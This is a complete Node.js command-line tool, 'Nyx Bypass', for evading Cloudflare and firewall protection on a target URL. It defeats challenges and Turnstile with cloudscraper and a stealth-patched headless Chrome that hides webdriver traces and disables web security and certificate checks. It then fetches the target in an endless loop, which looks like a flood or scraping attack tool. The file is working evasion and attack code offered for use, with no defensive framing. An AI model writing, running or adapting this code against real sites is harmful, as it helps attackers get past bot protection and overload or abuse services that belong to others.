#!/usr/bin/env node

/**
 * Nyx Bypass CLI v1/v2 - Advanced Cloudflare & Firewall Evasion
 * Usage: node bypass.js <target_url>
 * Dependencies: npm install cloudscraper puppeteer-extra puppeteer-extra-plugin-stealth chalk prompt-sync
 */

const cloudscraper = require('cloudscraper');
const puppeteer = require('puppeteer-extra');
const StealthPlugin = require('puppeteer-extra-plugin-stealth');
const chalk = require('chalk');
const prompt = require('prompt-sync')();

// Stealthify puppeteer
puppeteer.use(StealthPlugin());

// Attach stealth evasion to page (remove webdriver traces etc.)
async function setupStealthPage(page) {
  await page.evaluateOnNewDocument(() => {
    Object.defineProperty(navigator, 'webdriver', { get: () => false });
    Object.defineProperty(navigator, 'plugins', { get: () => [1,2,3,4,5] });
    Object.defineProperty(navigator, 'languages', { get: () => ['en-US', 'en'] });
  });
}

// Bypass V1: cloudscraper (auto-solve cloudflare IUAM, captcha, etc.)
async function bypassV1(targetUrl) {
  try {
    const response = await cloudscraper.get(targetUrl, {
      headers: {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.5',
      },
      // Solve delays, max retries
      cloudflareMaxTimeout: 30000,
      challengesToSolve: 3,
      followAllRedirects: true,
    });
    return response;
  } catch (err) {
    throw err;
  }
}

// Bypass V2: Headless browser with puppeteer-stealth, solves complex JS challenges + turnstile
async function bypassV2(targetUrl) {
  let browser;
  try {
    browser = await puppeteer.launch({
      headless: 'new',
      args: [
        '--no-sandbox',
        '--disable-setuid-sandbox',
        '--disable-infobars',
        '--disable-blink-features=AutomationControlled',
        '--disable-web-security',
        '--disable-features=IsolateOrigins,site-per-process',
        '--ignore-certificate-errors',
      ],
      ignoreDefaultArgs: ['--enable-automation'],
    });

    const page = await browser.newPage();
    await setupStealthPage(page);

    // Set viewport & user agent
    await page.setViewport({ width: 1366, height: 768 });
    await page.setUserAgent(
      'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36'
    );

    // Intercept requests to avoid loading unnecessary resources (speeds up bypass)
    await page.setRequestInterception(true);
    page.on('request', (req) => {
      const type = req.resourceType();
      if (['image', 'stylesheet', 'font', 'media'].includes(type)) {
        req.abort();
      } else {
        req.continue();
      }
    });

    // Go to target with timeout
    await page.goto(targetUrl, {
      waitUntil: 'networkidle2',
      timeout: 60000,
    });

    // Optionally wait for any cloudflare challenge to auto-resolve
    // cloudflare turnstile is usually handled automatically by stealth plugin
    await page.waitForFunction(() => {
      return !document.querySelector('#challenge-form, #cf-challenge, div[class*="turnstile"]');
    }, { timeout: 30000 }).catch(() => {});

    // Retrieve final page content
    const content = await page.content();
    await browser.close();
    return content;
  } catch (err) {
    if (browser) await browser.close();
    throw err;
  }
}

// Main runner
(async () => {
  const target = process.argv[2];
  if (!target) {
    console.log(chalk.red('Usage: node bypass.js <url>'));
    process.exit(1);
  }

  console.log(chalk.cyan(`\n⚡ Nyx Bypass Engine ⚡`));
  console.log(chalk.white(`Target: ${target}\n`));
  console.log('Select bypass version:');
  console.log('  [1] Bypass V1 (cloudscraper - cookie/jschallenge)');
  console.log('  [2] Bypass V2 (Puppeteer-Stealth - browser simulation)');
  const version = prompt('Choice (1/2): ');

  const bypassFn = version === '2' ? bypassV2 : bypassV1;
  const versionTag = version === '2' ? 'V2' : 'V1';

  console.log(chalk.yellow(`\nStarting non-stop bypass mode (${versionTag})...\n`));

  // Non-stop loop
  while (true) {
    try {
      const startTime = Date.now();
      const result = await bypassFn(target);
      const elapsed = ((Date.now() - startTime) / 1000).toFixed(2);
      // If content received (string) with length > 0, consider success
      if (result && typeof result === 'string' && result.length > 100) {
        console.log(
          chalk.green(`✔ BYPASS SUCCESS [${versionTag}] | Status: OK | Length: ${result.length} bytes | Time: ${elapsed}s`)
        );
      } else {
        console.log(
          chalk.red(`✘ BYPASS FAILED [${versionTag}] | Empty response | Time: ${elapsed}s`)
        );
      }
    } catch (err) {
      console.log(
        chalk.red(`✘ BYPASS FAILED [${versionTag}] | Error: ${err.message.substring(0, 80)}`)
      );
    }
    // Tiny delay between attempts (not required but avoids hammer)
    await new Promise(r => setTimeout(r, 500));
  }
})();